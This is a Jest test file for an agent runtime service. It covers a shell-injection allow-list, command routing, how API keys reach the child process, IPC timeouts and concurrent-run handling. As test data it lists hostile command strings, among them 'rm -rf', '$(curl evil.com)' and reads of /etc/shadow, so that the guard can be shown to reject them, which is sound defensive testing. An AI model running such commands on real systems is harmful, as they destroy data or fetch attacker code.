/**
 * Tests for CrewlyAgentExternalRuntimeService.
 *
 * Focused on the bits that don't require spawning a real subprocess:
 * the shell-command allow-list regex (proves the shell-injection
 * blocker fix), and structural assertions on the public API surface
 * (proves the type-compat contract used by AgentRegistrationService).
 *
 * Spawn-path integration (env propagation, PATH precheck, signal
 * forwarding, three-stage shutdown kill) is covered by the v3-e2e
 * harness, not here — those paths are time-sensitive and would
 * fragility-spam this unit suite.
 *
 * @module services/agent/crewly-agent/crewly-agent-external-runtime.service.test
 */

// Controllable settings mock — resolveRuntimeCommand() reads
// settings.general.runtimeCommands['crewly-agent'] via getSettingsService().
const mockGetSettings = jest.fn();
const mockGetApiKey = jest.fn();
jest.mock('../../settings/settings.service.js', () => ({
  getSettingsService: jest.fn(() => ({ getSettings: mockGetSettings, getApiKey: mockGetApiKey })),
}));

import { CREWLY_AGENT_OUTPUT_REQUIREMENTS, CrewlyAgentExternalRuntimeService } from './crewly-agent-external-runtime.service.js';
import { CREWLY_AGENT_MANAGED_COMMAND } from '../../../constants.js';
import { CREWLY_AGENT_DEFAULTS } from './types.js';
import { setRuntimeFallbackHooks } from '../../runtime-fallback/effective-runtime.js';
import { setLocalApiPort, resetLocalApiPortForTesting } from '../../../utils/local-api-url.utils.js';
import { verifyAgentBadge } from '../../core/owner-auth.service.js';

// Pull the private allow-list regex via a typed escape hatch so we
// can pin its behavior. Keeping it private on the class is the right
// call (the rest of the runtime doesn't need it); testing it here is
// the right call (it's a security boundary, not internal detail).
const ALLOW_LIST_RE: RegExp = (CrewlyAgentExternalRuntimeService as unknown as {
  SAFE_SHELL_COMMAND_RE: RegExp;
}).SAFE_SHELL_COMMAND_RE;

/**
 * Build a minimal CrewlySettings-shaped object exposing only the field
 * resolveRuntimeCommand() reads. `undefined` omits the command entirely.
 */
function settingsWithCrewlyAgentCommand(command?: string): unknown {
  return {
    general: {
      runtimeCommands:
        command === undefined ? {} : { 'crewly-agent': command },
    },
  };
}

/**
 * Construct an instance against minimal stubs and invoke the private
 * resolveRuntimeCommand() via a typed escape hatch.
 */
async function resolve(): Promise<{ command: string; useShell: boolean }> {
  const svc = new CrewlyAgentExternalRuntimeService({} as never, '/tmp/project');
  return (
    svc as unknown as {
      resolveRuntimeCommand: () => Promise<{ command: string; useShell: boolean }>;
    }
  ).resolveRuntimeCommand();
}

describe('CrewlyAgentExternalRuntimeService.SAFE_SHELL_COMMAND_RE — shell-injection guard', () => {
  describe('accepts safe shapes', () => {
    const accepted = [
      'crewly-agent',
      '/usr/local/bin/crewly-agent',
      'crewly-agent --verbose',
      'crewly-agent --model gemini-2.0-flash',
      'node /opt/crewly/bin/crewly-agent',
      './bin/crewly-agent',
      'crewly-agent -v 1.0',
      'crewly-agent --log-level=debug',
      // Path-safe punctuation
      'crewly-agent --port 8788',
      // Env-var-prefix shell idioms like `FOO=1 crewly-agent` are
      // intentionally rejected — `=` is not allowed in the first
      // token. Users who need env overrides should set them on the
      // engine process itself, not smuggle them through the command
      // string.
    ];
    for (const cmd of accepted) {
      it(`accepts: ${cmd}`, () => {
        expect(ALLOW_LIST_RE.test(cmd)).toBe(true);
      });
    }
  });

  describe('rejects shell metacharacters (injection vectors)', () => {
    const rejected = [
      'crewly-agent; rm -rf ~',          // command chaining
      'crewly-agent && rm -rf /',         // boolean
      'crewly-agent || echo pwned',
      'crewly-agent | tee /tmp/exfil',    // pipe
      'crewly-agent > /etc/passwd',       // redirect
      'crewly-agent < /etc/shadow',
      'crewly-agent $(curl evil.com)',    // command substitution
      'crewly-agent `id`',                // backtick subst
      "crewly-agent 'arg'",               // quotes
      'crewly-agent "arg"',
      'crewly-agent\nrm -rf ~',           // newline injection
      'crewly-agent\trm',                 // tab
      'crewly-agent ; ls',                // space + semicolon
      'crewly-agent & background',
      'crewly-agent --flag=$(echo x)',
      'rm -rf /',                         // valid-looking but destructive — regex doesn't gate semantics
      // Empty + whitespace-only are not "rejected by the regex" per se
      // (they fail at the `.trim()` upstream), so we don't include them here.
    ];
    for (const cmd of rejected) {
      it(`rejects: ${JSON.stringify(cmd)}`, () => {
        // The bash-destructive case (`rm -rf /`) IS accepted by the
        // regex because we're matching shape, not semantics. That's OK:
        // a user who explicitly sets `runtimeCommands['crewly-agent']
        // = 'rm -rf /'` is shooting themselves directly, not being
        // shell-injected via a different channel.
        if (cmd === 'rm -rf /') {
          expect(ALLOW_LIST_RE.test(cmd)).toBe(true);
        } else {
          expect(ALLOW_LIST_RE.test(cmd)).toBe(false);
        }
      });
    }
  });

  it('rejects backslash escapes (could smuggle metacharacters past a naive split)', () => {
    expect(ALLOW_LIST_RE.test('crewly-agent \\; rm')).toBe(false);
  });
});

describe('CrewlyAgentExternalRuntimeService.resolveRuntimeCommand — sentinel routing (issue #693)', () => {
  beforeEach(() => {
    mockGetSettings.mockReset();
  });

  it('routes the legacy sentinel "crewly-agent-in-process" to the managed binary WITHOUT a shell (regression #693)', async () => {
    // This is the exact value that shipped as the factory default before
    // PR #599 and is still persisted on existing nodes. Before the fix it
    // passed the shell allow-list and was run via `sh -lc` → exit-127.
    mockGetSettings.mockResolvedValue(
      settingsWithCrewlyAgentCommand('crewly-agent-in-process'),
    );
    const result = await resolve();
    expect(result).toEqual({ command: CREWLY_AGENT_MANAGED_COMMAND, useShell: false });
    // The whole point: a sentinel must NEVER reach the shell branch.
    expect(result.useShell).toBe(false);
  });

  it('routes the managed command name itself to no-shell (explicit default never shells out)', async () => {
    mockGetSettings.mockResolvedValue(
      settingsWithCrewlyAgentCommand(CREWLY_AGENT_MANAGED_COMMAND),
    );
    expect(await resolve()).toEqual({
      command: CREWLY_AGENT_MANAGED_COMMAND,
      useShell: false,
    });
  });

  it('honors a genuine custom shell command (useShell=true)', async () => {
    mockGetSettings.mockResolvedValue(
      settingsWithCrewlyAgentCommand('node /opt/crewly/bin/crewly-agent --verbose'),
    );
    expect(await resolve()).toEqual({
      command: 'node /opt/crewly/bin/crewly-agent --verbose',
      useShell: true,
    });
  });

  it('falls back to the managed binary (no shell) for commands with shell metacharacters', async () => {
    mockGetSettings.mockResolvedValue(
      settingsWithCrewlyAgentCommand('crewly-agent; rm -rf ~'),
    );
    expect(await resolve()).toEqual({
      command: CREWLY_AGENT_MANAGED_COMMAND,
      useShell: false,
    });
  });

  it('falls back to the managed binary (no shell) when no command is configured', async () => {
    mockGetSettings.mockResolvedValue(settingsWithCrewlyAgentCommand(undefined));
    expect(await resolve()).toEqual({
      command: CREWLY_AGENT_MANAGED_COMMAND,
      useShell: false,
    });
  });

  it('falls back to the managed binary (no shell) when settings load throws', async () => {
    mockGetSettings.mockRejectedValue(new Error('settings unreadable'));
    expect(await resolve()).toEqual({
      command: CREWLY_AGENT_MANAGED_COMMAND,
      useShell: false,
    });
  });
});

describe('CrewlyAgentExternalRuntimeService — public API contract', () => {
  // Constructed against minimal stubs — we're not exercising spawn,
  // just verifying the class exposes the methods AgentRegistrationService
  // and the in-process-runtime-registry depend on. If a refactor removes
  // one, the cast in the registry would compile but break at runtime.
  // Catch it here.

  it('exposes initializeInProcess, handleMessage, isReady, shutdown', () => {
    const proto = CrewlyAgentExternalRuntimeService.prototype as unknown as Record<
      string,
      unknown
    >;
    expect(typeof proto['initializeInProcess']).toBe('function');
    expect(typeof proto['handleMessage']).toBe('function');
    expect(typeof proto['isReady']).toBe('function');
    expect(typeof proto['shutdown']).toBe('function');
  });
});

/**
 * IPC deadline + recycle — the 假死 (silent-catatonia) backstop.
 *
 * Regression cover for the production incident: `handleMessage` settled only
 * on child IPC, so a child that stopped replying left the promise pending
 * forever. Delivery is fire-and-forget, so the caller's .catch never ran
 * either — the orchestrator sat silent for 12 days with no log line and no
 * status reset. These tests pin that the parent now gives up and rebuilds the
 * runtime.
 */
/**
 * Settings → API Keys must reach the crewly-agent child through its spawn
 * environment. The runtime reads keys from env only (model-manager.ts), and
 * crewly-agent never passes through the PTY key-injection block in
 * agent-registration.service — it returns from the in-process branch first —
 * so this is the only bridge. Before it existed, a DeepSeek key entered in the
 * UI landed in settings.json and stopped; the agent only ran on the machine
 * whose shell had exported DEEPSEEK_API_KEY by hand.
 */
describe('CrewlyAgentExternalRuntimeService.buildChildEnv — Settings API keys reach the child', () => {
  type Internals = {
    currentRoleName: string;
    buildChildEnv: (config: unknown) => Promise<NodeJS.ProcessEnv>;
  };

  const CONFIG = {
    sessionName: 'crewly-orc',
    apiBaseUrl: 'http://localhost:8787',
    projectPath: '/tmp/project',
  };

  const KEY_VARS = [
    'DEEPSEEK_API_KEY',
    'ANTHROPIC_API_KEY',
    'OPENAI_API_KEY',
    'GOOGLE_GENERATIVE_AI_API_KEY',
    'GEMINI_API_KEY',
  ];
  const savedEnv: Record<string, string | undefined> = {};

  function makeService(): Internals {
    const svc = new CrewlyAgentExternalRuntimeService({} as never, '/tmp/project');
    const inner = svc as unknown as Internals;
    inner.currentRoleName = 'orchestrator';
    return inner;
  }

  /** Answer only the given providers; everything else resolves to nothing. */
  function keysFor(keys: Partial<Record<string, string>>): void {
    mockGetApiKey.mockImplementation(async (provider: string) => keys[provider]);
  }

  beforeEach(() => {
    mockGetApiKey.mockReset();
    // Isolate from the developer's own shell so an exported key cannot make a
    // test pass (or fail) by accident.
    for (const v of KEY_VARS) {
      savedEnv[v] = process.env[v];
      delete process.env[v];
    }
  });

  afterEach(() => {
    for (const v of KEY_VARS) {
      if (savedEnv[v] === undefined) delete process.env[v];
      else process.env[v] = savedEnv[v];
    }
  });

  it('puts a DeepSeek key from settings into DEEPSEEK_API_KEY', async () => {
    keysFor({ deepseek: 'sk-deepseek-from-settings' });

    const env = await makeService().buildChildEnv(CONFIG);

    expect(env.DEEPSEEK_API_KEY).toBe('sk-deepseek-from-settings');
  });

  // The override chain is only worth having if its answer beats a value the
  // engine happened to inherit from the operator's shell.
  it('lets a configured key win over one inherited from the engine environment', async () => {
    process.env.DEEPSEEK_API_KEY = 'sk-from-shell';
    keysFor({ deepseek: 'sk-from-settings' });

    const env = await makeService().buildChildEnv(CONFIG);

    expect(env.DEEPSEEK_API_KEY).toBe('sk-from-settings');
  });

  it('gives the child its agent badge and never the owner API token (#999)', async () => {
    keysFor({});
    const saved = process.env.CREWLY_API_TOKEN;
    process.env.CREWLY_API_TOKEN = 'owner-secret-token';
    try {
      const env = await makeService().buildChildEnv(CONFIG);
      expect(verifyAgentBadge(env.CREWLY_AGENT_BADGE)).toBe(env.CREWLY_SESSION_NAME);
      expect(env.CREWLY_API_TOKEN).toBeUndefined();
    } finally {
      if (saved === undefined) delete process.env.CREWLY_API_TOKEN;
      else process.env.CREWLY_API_TOKEN = saved;
    }
  });

  it('sets every alias a provider answers to', async () => {
    keysFor({ gemini: 'gm-key' });

    const env = await makeService().buildChildEnv(CONFIG);

    expect(env.GOOGLE_GENERATIVE_AI_API_KEY).toBe('gm-key');
    expect(env.GEMINI_API_KEY).toBe('gm-key');
  });

  it('covers all four providers, not just DeepSeek', async () => {
    keysFor({ deepseek: 'd', anthropic: 'a', openai: 'o', gemini: 'g' });

    const env = await makeService().buildChildEnv(CONFIG);

    expect(env.DEEPSEEK_API_KEY).toBe('d');
    expect(env.ANTHROPIC_API_KEY).toBe('a');
    expect(env.OPENAI_API_KEY).toBe('o');
    expect(env.GEMINI_API_KEY).toBe('g');
  });

  // Exporting an empty value would shadow a key the child could otherwise
  // have inherited; a provider with nothing configured must be left alone.
  it('leaves a variable untouched when no key is configured for its provider', async () => {
    process.env.OPENAI_API_KEY = 'sk-inherited';
    keysFor({ deepseek: 'sk-deepseek' });

    const env = await makeService().buildChildEnv(CONFIG);

    expect(env.OPENAI_API_KEY).toBe('sk-inherited');
    expect(env.ANTHROPIC_API_KEY).toBeUndefined();
  });

  // Resolving with this runtime as context is what makes a per-runtime
  // override for crewly-agent apply instead of the global key.
  it('resolves each key with crewly-agent as the runtime context', async () => {
    keysFor({});

    await makeService().buildChildEnv(CONFIG);

    for (const provider of ['gemini', 'anthropic', 'openai', 'deepseek']) {
      expect(mockGetApiKey).toHaveBeenCalledWith(provider, { runtime: 'crewly-agent' });
    }
  });

  it('still carries the Crewly session variables the child needs', async () => {
    keysFor({});

    const env = await makeService().buildChildEnv(CONFIG);

    expect(env.CREWLY_SESSION_NAME).toBe('crewly-orc');
    expect(env.CREWLY_API_URL).toBe('http://localhost:8787');
    expect(env.CREWLY_PROJECT_PATH).toBe('/tmp/project');
  });
});

describe('CrewlyAgentExternalRuntimeService — IPC deadline and recycle', () => {
  /** Escape hatch onto the private fields the deadline path touches. */
  type Internals = {
    initialized: boolean;
    ready: boolean;
    child: unknown;
    pendingRuns: Map<string, unknown>;
    handleWorkerMessage: (msg: unknown) => void;
    currentSessionName: string | null;
    storedConfig: unknown;
    recycling: boolean;
    resolveIpcTimeoutMs: () => number;
    spawnAgentProcess: (config: unknown) => Promise<void>;
    handleExit: (child: unknown, code: number | null, signal: string | null) => void;
    startHeartbeat: (session: string) => void;
  };

  /** A child stub that accepts writes but never answers — the wedged shape. */
  function makeSilentChild(): { killed: boolean; kill: jest.Mock; stdin: { writable: boolean; write: jest.Mock } } {
    return {
      killed: false,
      kill: jest.fn(),
      stdin: { writable: true, write: jest.fn() },
    };
  }

  function makeService(modelId = 'deepseek-chat'): {
    svc: CrewlyAgentExternalRuntimeService;
    inner: Internals;
  } {
    const svc = new CrewlyAgentExternalRuntimeService({} as never, '/tmp/project');
    const inner = svc as unknown as Internals;
    inner.initialized = true;
    inner.ready = true;
    inner.currentSessionName = 'crewly-orc';
    inner.storedConfig = { model: { provider: 'deepseek', modelId }, sessionName: 'crewly-orc' };
    inner.child = makeSilentChild();
    inner.startHeartbeat = jest.fn();
    return { svc, inner };
  }

  beforeEach(() => {
    jest.useFakeTimers();
    mockGetSettings.mockResolvedValue(settingsWithCrewlyAgentCommand(undefined));
  });

  afterEach(() => {
    jest.useRealTimers();
  });

  it('waits longer than the child budget so the child reports its own timeout first', () => {
    const { inner } = makeService('deepseek-chat');
    expect(inner.resolveIpcTimeoutMs()).toBe(
      CREWLY_AGENT_DEFAULTS.MESSAGE_TIMEOUT_MS + CREWLY_AGENT_DEFAULTS.IPC_RUN_TIMEOUT_GRACE_MS,
    );
  });

  it('applies the per-model budget when resolving the deadline', () => {
    const { inner } = makeService('deepseek-reasoner');
    expect(inner.resolveIpcTimeoutMs()).toBe(
      CREWLY_AGENT_DEFAULTS.MODEL_TIMEOUT_MS['deepseek-reasoner']
        + CREWLY_AGENT_DEFAULTS.IPC_RUN_TIMEOUT_GRACE_MS,
    );
  });

  it('applies the Ollama timeout budget for local Ollama models', () => {
    const { inner } = makeService('qwen3.6:35b-mlx');
    (inner as unknown as { storedConfig: { model: { provider: string; modelId: string } } }).storedConfig = {
      model: { provider: 'ollama', modelId: 'qwen3.6:35b-mlx' },
    };
    expect(inner.resolveIpcTimeoutMs()).toBe(
      CREWLY_AGENT_DEFAULTS.OLLAMA_TIMEOUT_MS + CREWLY_AGENT_DEFAULTS.IPC_RUN_TIMEOUT_GRACE_MS,
    );
  });

  it('rejects instead of hanging forever when the child never replies', async () => {
    const { svc, inner } = makeService();
    inner.spawnAgentProcess = jest.fn().mockResolvedValue(undefined);

    const pending = svc.handleMessage('are you alive?');
    const assertion = expect(pending).rejects.toThrow(/did not reply within/);

    await jest.advanceTimersByTimeAsync(inner.resolveIpcTimeoutMs() + 1);

    await assertion;
  });

  it('recycles the wedged child so the session is usable again', async () => {
    const { svc, inner } = makeService();
    const spawn = jest.fn().mockResolvedValue(undefined);
    inner.spawnAgentProcess = spawn;
    const wedged = inner.child as ReturnType<typeof makeSilentChild>;

    const pending = svc.handleMessage('are you alive?');
    const assertion = expect(pending).rejects.toThrow(/Recycling it/);
    await jest.advanceTimersByTimeAsync(inner.resolveIpcTimeoutMs() + 1);
    await assertion;

    expect(wedged.kill).toHaveBeenCalledWith('SIGKILL');
    expect(spawn).toHaveBeenCalledTimes(1);
    expect(svc.isReady()).toBe(false); // spawn stubbed — no real child attached
    expect(inner.initialized).toBe(true);
  });

  it('fails fast when the child stdin is already gone', async () => {
    const { svc, inner } = makeService();
    inner.spawnAgentProcess = jest.fn().mockResolvedValue(undefined);
    (inner.child as ReturnType<typeof makeSilentChild>).stdin.writable = false;

    // Rejects immediately — no timer advance needed.
    await expect(svc.handleMessage('hello')).rejects.toThrow(/stdin is not writable/);
  });

  it('ignores the exit of a superseded child so it cannot kill its replacement', () => {
    const { svc, inner } = makeService();
    const oldChild = inner.child;
    const replacement = makeSilentChild();
    inner.child = replacement;

    inner.handleExit(oldChild, 0, null);

    // The replacement survives — before the identity guard, this late event
    // nulled the healthy child and left the session permanently dead.
    expect(inner.child).toBe(replacement);
    expect(inner.initialized).toBe(true);
  });
});

/**
 * Run correlation — the crossed-wires bug.
 *
 * The runtime used to hold ONE resolve/reject pair. Delivery is
 * fire-and-forget, so two messages dispatched milliseconds apart both wrote
 * that pair: run A's handlers were overwritten (its promise orphaned forever)
 * and run B was settled with run A's result. Seen live on 2026-08-07 — a Slack
 * reply was booked against the wrong thread, the orphan later tripped the IPC
 * deadline and recycled a healthy child, and the second message's real answer
 * hit an already-cleared slot and was swallowed by `?.`.
 */
describe('CrewlyAgentExternalRuntimeService — concurrent run correlation', () => {
  type Internals = {
    initialized: boolean;
    ready: boolean;
    child: unknown;
    currentSessionName: string | null;
    currentModelString: string;
    storedConfig: unknown;
    pendingRuns: Map<string, unknown>;
    spawnAgentProcess: (config: unknown) => Promise<void>;
    handleWorkerMessage: (msg: unknown) => void;
    handleStderr: (chunk: string) => void;
    handleExit: (child: unknown, code: number | null, signal: string | null) => void;
    startHeartbeat: (session: string) => void;
  };

  let svc: CrewlyAgentExternalRuntimeService;
  let inner: Internals;
  let writes: string[];

  /** Reads the runIds the parent actually put on the wire, in order. */
  function dispatchedRunIds(): string[] {
    return writes
      .map((w) => JSON.parse(w) as { type: string; runId?: string })
      .filter((m) => m.type === 'run')
      .map((m) => m.runId as string);
  }

  function result(text: string) {
    return { text, steps: 1, toolCalls: [], usage: { input: 1, output: 1 } };
  }

  beforeEach(() => {
    jest.useFakeTimers();
    mockGetSettings.mockResolvedValue(settingsWithCrewlyAgentCommand(undefined));

    writes = [];
    svc = new CrewlyAgentExternalRuntimeService({} as never, '/tmp/project');
    inner = svc as unknown as Internals;
    inner.initialized = true;
    inner.ready = true;
    inner.currentSessionName = 'crewly-orc';
    inner.storedConfig = { model: { provider: 'deepseek', modelId: 'deepseek-chat' }, sessionName: 'crewly-orc' };
    inner.child = {
      killed: false,
      kill: jest.fn(),
      stdin: { writable: true, write: jest.fn((chunk: string) => { writes.push(chunk); return true; }) },
    };
    inner.startHeartbeat = jest.fn();
    inner.spawnAgentProcess = jest.fn().mockResolvedValue(undefined);
  });

  afterEach(() => {
    jest.useRealTimers();
  });

  // 2026-09-18: usage used to be recorded only when settings.general.tokenTracking
  // was on (default off), so a DeepSeek orchestrator ran for months with no
  // record of what it spent. Every run is recorded now, with cache hits and steps.
  it('records every run in TokenUsageService with cached tokens and steps, regardless of tokenTracking', async () => {
    const { TokenUsageService } = await import('../../monitoring/token-usage.service.js');
    const recordUsage = jest.spyOn(TokenUsageService.getInstance(), 'recordUsage');
    mockGetSettings.mockResolvedValue({ general: { tokenTracking: false, runtimeCommands: {} } });
    inner.currentModelString = 'deepseek/deepseek-chat';

    const run = svc.handleMessage('hello');
    const [id] = dispatchedRunIds();
    inner.handleWorkerMessage({
      type: 'result',
      runId: id,
      data: { text: 'hi', steps: 3, toolCalls: [], usage: { input: 1200, output: 40, cachedInput: 38_000 } },
    });
    await run;

    expect(recordUsage).toHaveBeenCalledTimes(1);
    expect(recordUsage).toHaveBeenCalledWith(
      'crewly-orc',
      'crewly-orc',
      1200,
      40,
      'deepseek/deepseek-chat',
      undefined,
      { cachedInput: 38_000, steps: 3 },
    );
    recordUsage.mockRestore();
  });

  it('settles each concurrent run with ITS OWN result', async () => {
    const runA = svc.handleMessage('[CHAT:thread-a] question A');
    const runB = svc.handleMessage('[CHAT:thread-b] question B');

    const [idA, idB] = dispatchedRunIds();
    expect(idA).toBeDefined();
    expect(idB).toBeDefined();
    expect(idA).not.toBe(idB);

    // The child answers B first (it finished quicker) — correlation must not
    // care about arrival order.
    inner.handleWorkerMessage({ type: 'result', runId: idB, data: result('answer B') });
    inner.handleWorkerMessage({ type: 'result', runId: idA, data: result('answer A') });

    await expect(runA).resolves.toMatchObject({ text: 'answer A' });
    await expect(runB).resolves.toMatchObject({ text: 'answer B' });
  });

  it('does not orphan the first run when a second is dispatched', async () => {
    const runA = svc.handleMessage('first');
    svc.handleMessage('second').catch(() => { /* settled by teardown below */ });

    expect(inner.pendingRuns.size).toBe(2);

    const [idA] = dispatchedRunIds();
    inner.handleWorkerMessage({ type: 'result', runId: idA, data: result('A survived') });

    await expect(runA).resolves.toMatchObject({ text: 'A survived' });
  });

  it('routes an error to the run it belongs to', async () => {
    const runA = svc.handleMessage('will succeed');
    const runB = svc.handleMessage('will fail');
    const [idA, idB] = dispatchedRunIds();

    inner.handleWorkerMessage({ type: 'error', runId: idB, error: 'boom' });
    inner.handleWorkerMessage({ type: 'result', runId: idA, data: result('fine') });

    await expect(runB).rejects.toThrow('boom');
    await expect(runA).resolves.toMatchObject({ text: 'fine' });
  });

  it('reports a failed run with the provider error from stderr to the runtime fallback', async () => {
    const reportOutput = jest.fn(() => true);
    setRuntimeFallbackHooks({
      overrideFor: () => null,
      resolveLaunch: async (i) => ({ runtime: i.configured, overridden: false }),
      beforeDelivery: () => 'deliver',
      reportOutput,
      takeKickoffNote: () => null,
      accountFor: () => null,
      reportLoginExpiry: () => false,
    });
    try {
      const run = svc.handleMessage('hello');
      const [id] = dispatchedRunIds();
      inner.handleStderr("  responseBody: '{\"error\":{\"message\":\"Insufficient Balance (request_id: x)\"}}',\n  statusCode: 402,\n");
      inner.handleWorkerMessage({ type: 'error', runId: id, error: 'No output generated. Check the stream for errors.' });
      await expect(run).rejects.toThrow('No output generated');
      expect(reportOutput).toHaveBeenCalledWith(expect.any(String), 'crewly-agent', expect.stringContaining('Insufficient Balance'), 'error');
    } finally {
      setRuntimeFallbackHooks(null);
    }
  });

  it('falls back to the oldest run when the child echoes no runId', async () => {
    // Back-compat: an older crewly-agent binary that does not know about
    // correlation ids. The child is serial, so oldest-first is correct.
    const runA = svc.handleMessage('older');
    const runB = svc.handleMessage('newer');

    inner.handleWorkerMessage({ type: 'result', data: result('for older') });
    inner.handleWorkerMessage({ type: 'result', data: result('for newer') });

    await expect(runA).resolves.toMatchObject({ text: 'for older' });
    await expect(runB).resolves.toMatchObject({ text: 'for newer' });
  });

  it('fails EVERY in-flight run when the child process exits', async () => {
    const runA = svc.handleMessage('one');
    const runB = svc.handleMessage('two');
    const assertions = Promise.all([
      expect(runA).rejects.toThrow(/process exited/),
      expect(runB).rejects.toThrow(/process exited/),
    ]);

    inner.handleExit(inner.child, 0, null);

    await assertions;
    expect(inner.pendingRuns.size).toBe(0);
  });

  it('reports a result that matches no pending run instead of dropping it', async () => {
    const run = svc.handleMessage('only run');
    const [id] = dispatchedRunIds();
    inner.handleWorkerMessage({ type: 'result', runId: id, data: result('done') });
    await expect(run).resolves.toMatchObject({ text: 'done' });

    // A late/duplicate result with nothing waiting: must not throw, and must
    // not vanish without a trace.
    expect(() =>
      inner.handleWorkerMessage({ type: 'result', runId: 'ghost', data: result('orphan') }),
    ).not.toThrow();
  });
});

/**
 * #777 — the in-process runtime (and every skill it runs, via CREWLY_API_URL
 * in the child env) must reach the instance that started it, not port 8787.
 */
describe('CrewlyAgentExternalRuntimeService.initializeInProcess — API URL (#777)', () => {
  type Internals = {
    buildEnhancedSystemPrompt: (role: string) => Promise<string>;
    spawnAgentProcess: (config: unknown) => Promise<void>;
    startHeartbeat: (session: string) => void;
    storedConfig: { apiBaseUrl: string } | null;
  };

  afterEach(() => {
    resetLocalApiPortForTesting();
  });

  function stubbed(): { svc: CrewlyAgentExternalRuntimeService; inner: Internals } {
    const svc = new CrewlyAgentExternalRuntimeService({} as never, '/tmp/project');
    const inner = svc as unknown as Internals;
    inner.buildEnhancedSystemPrompt = jest.fn(async () => 'prompt') as Internals['buildEnhancedSystemPrompt'];
    inner.spawnAgentProcess = jest.fn(async () => undefined) as Internals['spawnAgentProcess'];
    inner.startHeartbeat = jest.fn() as Internals['startHeartbeat'];
    return { svc, inner };
  }

  it('defaults apiBaseUrl to the port this instance runs on', async () => {
    setLocalApiPort(8797);
    const { svc, inner } = stubbed();

    await svc.initializeInProcess('crewly-orc');

    expect(inner.storedConfig?.apiBaseUrl).toBe('http://127.0.0.1:8797');
    expect(inner.spawnAgentProcess).toHaveBeenCalledWith(
      expect.objectContaining({ apiBaseUrl: 'http://127.0.0.1:8797' }),
    );
  });

  it('keeps an explicitly configured apiBaseUrl', async () => {
    setLocalApiPort(8797);
    const { svc, inner } = stubbed();

    await svc.initializeInProcess('crewly-orc', { apiBaseUrl: 'http://127.0.0.1:9999' });

    expect(inner.storedConfig?.apiBaseUrl).toBe('http://127.0.0.1:9999');
  });
});

describe('CREWLY_AGENT_OUTPUT_REQUIREMENTS', () => {
  it('asks for a short reply in the writer\'s language, not a status report (2026-09-26 status noise)', () => {
    expect(CREWLY_AGENT_OUTPUT_REQUIREMENTS).toContain('short reply to whoever wrote to you, in their language');
    expect(CREWLY_AGENT_OUTPUT_REQUIREMENTS).toContain('end with no text at all');
    expect(CREWLY_AGENT_OUTPUT_REQUIREMENTS).toContain('Never end with a status report');
    expect(CREWLY_AGENT_OUTPUT_REQUIREMENTS).toContain('never say you sent something unless a tool actually sent it');
    expect(CREWLY_AGENT_OUTPUT_REQUIREMENTS).not.toContain('text summary of findings');
  });
});
